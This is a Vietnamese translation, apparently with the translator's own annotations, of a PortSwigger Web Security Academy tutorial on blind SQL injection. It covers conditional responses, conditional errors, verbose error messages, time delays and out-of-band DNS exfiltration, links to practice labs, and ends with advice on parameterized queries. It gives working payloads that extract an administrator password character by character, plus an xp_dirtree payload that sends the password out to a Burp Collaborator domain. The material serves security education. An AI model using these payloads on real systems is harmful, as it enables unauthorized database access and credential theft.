LINK: https://portswigger.net/web-security/sql-injection/blind

# Blind SQL injection

Trong phần này, chúng tôi mô tả các kỹ thuật để tìm và khai thác các lỗ hổng blind SQL injection.

# Blind SQL injection là gì?

Blind SQL injection xảy ra khi một ứng dụng có lỗ hổng SQL injection, nhưng các HTTP response của nó không chứa kết quả của truy vấn SQL liên quan hoặc chi tiết về bất kỳ lỗi cơ sở dữ liệu nào.

Nhiều kỹ thuật như [UNION attacks](https://hackmd.io/@null1506/r1R_Imdvbe) không hiệu quả đối với các lỗ hổng blind SQL injection. Lý do là vì chúng phụ thuộc vào khả năng nhìn thấy kết quả của truy vấn được inject vào trong các phản hồi của ứng dụng. Vẫn có thể khai thác blind SQL injection để truy cập dữ liệu trái phép, nhưng cần phải sử dụng các kỹ thuật khác.

# Khai thác blind SQL injection bằng cách kích hoạt các phản hồi có điều kiện

Hãy xem xét một ứng dụng sử dụng cookie theo dõi để thu thập các phân tích về việc sử dụng. Các request gửi đến ứng dụng bao gồm một header cookie như sau:
```
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```
Khi một request chứa cookie `TrackingId` được xử lý, ứng dụng sử dụng một truy vấn SQL để xác định liệu đây có phải là người dùng đã biết hay không:
```
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```
Truy vấn này có lỗ hổng SQL injection, nhưng kết quả từ truy vấn không được trả về cho người dùng. Tuy nhiên, ứng dụng lại có hành vi khác nhau tùy thuộc vào việc truy vấn có trả về dữ liệu hay không. Nếu bạn gửi một TrackingId đã được nhận diện, truy vấn sẽ trả về dữ liệu và bạn sẽ nhận được thông báo “Welcome back” trong phản hồi.

Hành vi này là đủ để có thể khai thác lỗ hổng blind SQL injection. Bạn có thể thu thập thông tin bằng cách kích hoạt các phản hồi khác nhau một cách có điều kiện, tùy thuộc vào điều kiện được inject vào.

Để hiểu cách khai thác này hoạt động, giả sử rằng hai yêu cầu được gửi lần lượt với các giá trị cookie `TrackingId` sau:
```
...xyz' AND '1'='1
...xyz' AND '1'='2
```
* Giá trị đầu tiên khiến truy vấn trả về kết quả, bởi vì điều kiện được inject vào `AND '1'='1` là đúng. Kết quả là thông báo “Welcome back” được hiển thị.
* Giá trị thứ hai khiến truy vấn không trả về bất kỳ kết quả nào, bởi vì điều kiện được inject vào là sai. Thông báo “Welcome back” không được hiển thị.

Điều này cho phép chúng ta xác định câu trả lời cho bất kỳ điều kiện được inject đơn lẻ nào, và trích xuất dữ liệu từng phần một.

Ví dụ, giả sử có một bảng tên là `Users` với các cột `Username` và `Password`, và một người dùng tên là `Administrator`. Bạn có thể xác định mật khẩu của người dùng này bằng cách gửi một loạt các đầu vào để kiểm tra từng kí tự một của mật khẩu.

Để làm điều này, bắt đầu với đầu vào sau:
```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```
Điều này trả về thông báo “Welcome back”, cho thấy rằng điều kiện được inject là đúng, và do đó ký tự đầu tiên của mật khẩu lớn hơn `m`.

Tiếp theo, chúng ta gửi đầu vào sau:
```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```
Điều này không trả về thông báo “Welcome back”, cho thấy rằng điều kiện được chèn là sai, và do đó ký tự đầu tiên của mật khẩu không lớn hơn `t`.

Cuối cùng, chúng ta gửi đầu vào sau, và nó trả về thông báo “Welcome back”, qua đó xác nhận rằng ký tự đầu tiên của mật khẩu là `s`:
```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```
Chúng ta có thể tiếp tục quy trình này để xác định một cách có hệ thống toàn bộ mật khẩu của người dùng Administrator.

>Note
Hàm `SUBSTRING` được gọi là `SUBSTR` trên một số loại cơ sở dữ liệu. Để biết thêm chi tiết, hãy xem [SQL injection cheat sheet](https://hackmd.io/@null1506/rkzbBquP-g).

#### LAB PRACTITIONER
[Blind SQL injection with conditional responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)

# SQL injection dựa trên lỗi (Error-based SQL injection)

Error-based SQL injection đề cập đến các trường hợp mà bạn có thể sử dụng thông báo lỗi để trích xuất hoặc suy luận dữ liệu nhạy cảm từ cơ sở dữ liệu, ngay cả trong các ngữ cảnh blind. Các khả năng phụ thuộc vào cấu hình của cơ sở dữ liệu và các loại lỗi mà bạn có thể kích hoạt:
* Bạn có thể buộc ứng dụng trả về một phản hồi lỗi cụ thể dựa trên kết quả của một biểu thức boolean. Bạn có thể khai thác điều này theo cùng cách với các phản hồi có điều kiện ([conditional responses](https://hackmd.io/eN8_l23KQQ6lwIkxyQnqCw#Khai-th%C3%A1c-blind-SQL-injection-b%E1%BA%B1ng-c%C3%A1ch-k%C3%ADch-ho%E1%BA%A1t-c%C3%A1c-ph%E1%BA%A3n-h%E1%BB%93i-c%C3%B3-%C4%91i%E1%BB%81u-ki%E1%BB%87n)) mà chúng ta đã xem ở phần trước. Để biết thêm thông tin, hãy xem [Exploiting blind SQL injection by triggering conditional errors](https://hackmd.io/eN8_l23KQQ6lwIkxyQnqCw#Khai-th%C3%A1c-blind-SQL-injection-b%E1%BA%B1ng-c%C3%A1ch-k%C3%ADch-ho%E1%BA%A1t-l%E1%BB%97i-c%C3%B3-%C4%91i%E1%BB%81u-ki%E1%BB%87n-triggering-conditional-errors).
* Bạn có thể kích hoạt các thông báo lỗi xuất ra dữ liệu được trả về bởi truy vấn. Điều này về cơ bản biến các lỗ hổng blind SQL injection thành có thể nhìn thấy được. Để biết thêm thông tin, hãy xem [Extracting sensitive data via verbose SQL error messages](https://hackmd.io/eN8_l23KQQ6lwIkxyQnqCw#Tr%C3%ADch-xu%E1%BA%A5t-d%E1%BB%AF-li%E1%BB%87u-nh%E1%BA%A1y-c%E1%BA%A3m-th%C3%B4ng-qua-th%C3%B4ng-b%C3%A1o-l%E1%BB%97i-SQL-chi-ti%E1%BA%BFt-verbose-SQL-error-messages).

### Khai thác blind SQL injection bằng cách kích hoạt lỗi có điều kiện (triggering conditional errors)

Một số ứng dụng thực hiện các truy vấn SQL nhưng hành vi của chúng không thay đổi, bất kể truy vấn có trả về dữ liệu hay không. Kỹ thuật ở phần trước sẽ không hoạt động, bởi vì việc chèn các điều kiện boolean khác nhau không tạo ra sự khác biệt nào trong phản hồi của ứng dụng.

Trong nhiều trường hợp, có thể buộc ứng dụng trả về một phản hồi khác tùy thuộc vào việc có xảy ra lỗi SQL hay không. Bạn có thể sửa đổi truy vấn sao cho nó chỉ gây ra lỗi cơ sở dữ liệu nếu điều kiện là đúng. Rất thường xuyên, một lỗi không được xử lý do cơ sở dữ liệu ném ra sẽ gây ra một số khác biệt trong phản hồi của ứng dụng, chẳng hạn như một thông báo lỗi. Điều này cho phép bạn suy ra tính đúng sai của điều kiện được inject vào.

Để thấy cách điều này hoạt động, giả sử rằng hai request được gửi lần lượt với các giá trị cookie `TrackingId` sau:
```
xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a
```
Các đầu vào này sử dụng từ khóa `CASE` để kiểm tra một điều kiện và trả về một biểu thức khác nhau tùy thuộc vào việc biểu thức đó đúng hay sai:
* Với đầu vào đầu tiên, biểu thức `CASE` được đánh giá thành `'a'`, điều này không gây ra lỗi.
* Với đầu vào thứ hai, nó được đánh giá thành `1/0`, điều này gây ra lỗi chia cho 0.

Nếu lỗi gây ra sự khác biệt trong HTTP response của ứng dụng, bạn có thể sử dụng điều này để xác định liệu điều kiện được inject có đúng hay không.

Sử dụng kỹ thuật này, bạn có thể thu thập dữ liệu bằng cách kiểm tra từng ký tự một:
```
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```
>Note
Có nhiều cách khác nhau để kích hoạt lỗi có điều kiện, và các kỹ thuật khác nhau hoạt động tốt nhất trên các loại cơ sở dữ liệu khác nhau. Để biết thêm chi tiết, hãy xem [SQL injection cheat sheet](https://hackmd.io/@null1506/rkzbBquP-g).

#### LAB PRACTITIONER
[Blind SQL injection with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)

### Trích xuất dữ liệu nhạy cảm thông qua thông báo lỗi SQL chi tiết (verbose SQL error messages)

Việc cấu hình sai cơ sở dữ liệu đôi khi dẫn đến các thông báo lỗi chi tiết. Những thông báo này có thể cung cấp thông tin hữu ích cho kẻ tấn công. Ví dụ, hãy xem thông báo lỗi sau, xảy ra sau khi chèn một dấu nháy đơn vào tham số `id`:
```
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```
Thông báo này hiển thị toàn bộ truy vấn mà ứng dụng đã xây dựng bằng cách sử dụng đầu vào của chúng ta. Chúng ta có thể thấy rằng trong trường hợp này, chúng ta đang chèn vào một chuỗi được đặt trong dấu nháy đơn bên trong một mệnh đề `WHERE`. Điều này giúp việc xây dựng một truy vấn hợp lệ chứa payload độc hại trở nên dễ dàng hơn. Việc comment phần còn lại của truy vấn sẽ ngăn dấu nháy đơn thừa làm hỏng cú pháp.

Thỉnh thoảng, bạn có thể buộc ứng dụng tạo ra một thông báo lỗi chứa một phần dữ liệu được trả về bởi truy vấn. Điều này về cơ bản biến một lỗ hổng blind SQL injection thành có thể nhìn thấy được.

Bạn có thể sử dụng hàm `CAST()` để đạt được điều này. Hàm này cho phép bạn chuyển đổi một kiểu dữ liệu sang kiểu khác. Ví dụ, hãy tưởng tượng một truy vấn chứa câu lệnh sau:
```
CAST((SELECT example_column FROM example_table) AS int)
```
Thông thường, dữ liệu mà bạn đang cố đọc là một chuỗi. Việc cố gắng chuyển đổi chuỗi này sang một kiểu dữ liệu không tương thích, chẳng hạn như `int`, có thể gây ra một lỗi tương tự như sau:
```
ERROR: invalid input syntax for type integer: "Example data"
```
Loại truy vấn này cũng có thể hữu ích nếu việc giới hạn ký tự của lập trình viên ngăn bạn kích hoạt các phản hồi có điều kiện.

#### LAB PRACTITIONER
[Visible error-based SQL injection](https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based)

# Khai thác blind SQL injection bằng cách kích hoạt độ trễ thời gian

Nếu ứng dụng bắt lỗi cơ sở dữ liệu khi truy vấn SQL được thực thi và xử lý chúng một cách nhẹ nhàng, sẽ không có sự khác biệt nào trong phản hồi của ứng dụng. Điều này có nghĩa là kỹ thuật trước đó dùng để kích hoạt lỗi có điều kiện sẽ không hoạt động.

Trong tình huống này, thường có thể khai thác lỗ hổng blind SQL injection bằng cách kích hoạt độ trễ thời gian tùy thuộc vào việc điều kiện được chèn là đúng hay sai. Vì các truy vấn SQL thường được xử lý đồng bộ bởi ứng dụng, việc trì hoãn thực thi một truy vấn SQL cũng sẽ trì hoãn HTTP response. Điều này cho phép bạn xác định tính đúng sai của điều kiện được chèn dựa trên thời gian nhận được HTTP response.

Các kỹ thuật để kích hoạt độ trễ thời gian là đặc thù cho từng loại cơ sở dữ liệu đang được sử dụng. Ví dụ, trên Microsoft SQL Server, bạn có thể sử dụng các câu sau để kiểm tra một điều kiện và kích hoạt độ trễ tùy thuộc vào việc biểu thức là đúng hay sai:
```
'; IF (1=2) WAITFOR DELAY '0:0:10'--
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```
* Đầu vào đầu tiên không kích hoạt độ trễ, bởi vì điều kiện `1=2` là sai.
* Đầu vào thứ hai kích hoạt độ trễ 10 giây, bởi vì điều kiện `1=1` là đúng.

Sử dụng kỹ thuật này, chúng ta có thể thu thập dữ liệu bằng cách kiểm tra từng ký tự một:
```
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```
> Note
Có nhiều cách khác nhau để kích hoạt độ trễ thời gian trong các truy vấn SQL, và các kỹ thuật khác nhau áp dụng cho các loại cơ sở dữ liệu khác nhau. Để biết thêm chi tiết, hãy xem [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

#### LAB PRACTITIONER
[Blind SQL injection with time delays ->](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays)
#### LAB PRACTITIONER
[Blind SQL injection with time delays and information retrieval ->](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)

# Khai thác blind SQL injection bằng các kỹ thuật out-of-band (OAST)

Một ứng dụng có thể thực hiện cùng một truy vấn SQL như ví dụ trước nhưng theo cách bất đồng bộ. Ứng dụng tiếp tục xử lý yêu cầu của người dùng trong luồng ban đầu, và sử dụng một luồng khác để thực thi truy vấn SQL sử dụng tracking cookie. Truy vấn vẫn có lỗ hổng SQL injection, nhưng không có kỹ thuật nào được mô tả cho đến nay hoạt động. Phản hồi của ứng dụng không phụ thuộc vào việc truy vấn có trả về dữ liệu hay không, có xảy ra lỗi cơ sở dữ liệu hay không, hoặc thời gian thực thi truy vấn.

Trong tình huống này, thường có thể khai thác lỗ hổng blind SQL injection bằng cách kích hoạt các tương tác mạng out-of-band tới một hệ thống mà bạn kiểm soát. Những tương tác này có thể được kích hoạt dựa trên một điều kiện được inject vào để suy ra thông tin từng phần một. Hữu ích hơn, dữ liệu có thể được tuồn ra trực tiếp thông qua tương tác mạng.

Có thể sử dụng nhiều loại giao thức mạng khác nhau cho mục đích này, nhưng thông thường hiệu quả nhất là DNS (dịch vụ phân giải tên miền). Nhiều mạng trong môi trường vận hành thực tế (production networks) cho phép các truy vấn DNS gửi ra ngoài (egress) một cách tự do, bởi vì chúng đóng vai trò thiết yếu cho hoạt động bình thường của các hệ thống nội bộ. => Nghĩa là các quản trị viên mạng thường không chặn hoặc lọc khắt khe luồng dữ liệu đi ra (outbound) qua cổng 53 (DNS), vì nếu chặn thì máy chủ sẽ không thể tìm thấy các dịch vụ web hay API khác để hoạt động. => Vì tính chất "được tin tưởng" này, kẻ tấn công thường lợi dụng DNS để thực hiện kỹ thuật OAST (như tôi đã ví dụ ở trên) hoặc DNS Tunneling nhằm tuồn dữ liệu ra ngoài mà không bị tường lửa phát hiện.


Công cụ dễ sử dụng và đáng tin cậy nhất cho các kỹ thuật out-of-band techniques là [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator). Đây là một máy chủ cung cấp các triển khai tùy chỉnh của nhiều dịch vụ mạng khác nhau, bao gồm DNS. Nó cho phép bạn phát hiện khi nào các tương tác mạng xảy ra do việc gửi các payload riêng lẻ đến một ứng dụng có lỗ hổng. Burp Suite Professional bao gồm một client tích hợp sẵn được cấu hình để hoạt động với Burp Collaborator ngay từ đầu. Để biết thêm thông tin, hãy xem tài liệu về [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator).
![image](https://hackmd.io/_uploads/BJJ89Y_D-x.png)
![image](https://hackmd.io/_uploads/H17wcYODZl.png)

Các kỹ thuật để kích hoạt một truy vấn DNS là đặc thù cho từng loại cơ sở dữ liệu đang được sử dụng. Ví dụ, input dưới đây trên Microsoft SQL Server có thể được sử dụng để gây ra một truy vấn DNS tới một domain được chỉ định:
```
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```
Điều này khiến cơ sở dữ liệu thực hiện một truy vấn cho domain sau:
```
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```
Bạn có thể sử dụng [Burp Collaborator](https://portswigger.net/burp/documentation/collaborator) để tạo một subdomain duy nhất và thăm dò máy chủ Collaborator để xác nhận khi nào có bất kỳ truy vấn DNS nào xảy ra.

#### LAB PRACTITIONER
[Blind SQL injection with out-of-band interaction ->](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band)

Sau khi đã xác nhận được cách kích hoạt các tương tác out-of-band, bạn có thể sử dụng out-of-band channel để tuồn dữ liệu ra khỏi ứng dụng có lỗ hổng. Ví dụ:
```
'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
```
Đầu vào này đọc mật khẩu của người dùng Administrator, nối thêm một subdomain Collaborator duy nhất, và kích hoạt một truy vấn DNS. Truy vấn này cho phép bạn xem mật khẩu đã bị thu thập (OK giờ tôi đã hiểu tại sao khi ấn vào cái link của webhook thì nó sẽ có 1 phản hồi trả về, đó chính là thực hiện truy vấn DNS, nó sẽ trả về cho webhook biết hệ thống nào đang truy vấn dns tên miền của webhook; thì truy vấn domain hay subdomain đều sẽ trỏ đến webhook cả, tương tự burp collab):
```
S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net
```
Out-of-band (OAST) là một cách mạnh mẽ để phát hiện và khai thác blind SQL injection, do tỷ lệ thành công cao và khả năng tuồn dữ liệu trực tiếp thông qua kênh ngoài băng. Vì lý do này, các kỹ thuật OAST thường được ưu tiên ngay cả trong những tình huống mà các kỹ thuật khai thác blind khác vẫn hoạt động.

>Note
Có nhiều cách khác nhau để kích hoạt các tương tác out-of-band interactions, và các kỹ thuật khác nhau áp dụng cho các loại cơ sở dữ liệu khác nhau. Để biết thêm chi tiết, hãy xem [SQL injection cheat sheet](https://hackmd.io/@null1506/rkzbBquP-g).

#### LAB PRACTITIONER
[Blind SQL injection with out-of-band data exfiltration ->](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration)

# Làm thế nào để ngăn chặn các cuộc tấn công blind SQL injection?

Mặc dù các kỹ thuật cần thiết để tìm và khai thác các lỗ hổng blind SQL injection khác và phức tạp hơn so với SQL injection thông thường, các biện pháp cần thiết để ngăn chặn SQL injection là như nhau.

Giống như SQL injection thông thường, các cuộc tấn công blind SQL injection có thể được ngăn chặn thông qua việc sử dụng cẩn thận các truy vấn tham số hóa (parameterized queries), đảm bảo rằng đầu vào của người dùng không thể can thiệp vào cấu trúc của truy vấn SQL dự kiến.

> Read more
[How to prevent SQL injection](https://hackmd.io/lXisuYQVTL61yiyJTv-SSg#C%C3%A1ch-ph%C3%B2ng-ch%E1%BB%91ng-SQL-injection)
[Find blind SQL injection vulnerabilities using Burp Suite's web vulnerability scanner](https://portswigger.net/burp/vulnerability-scanner)
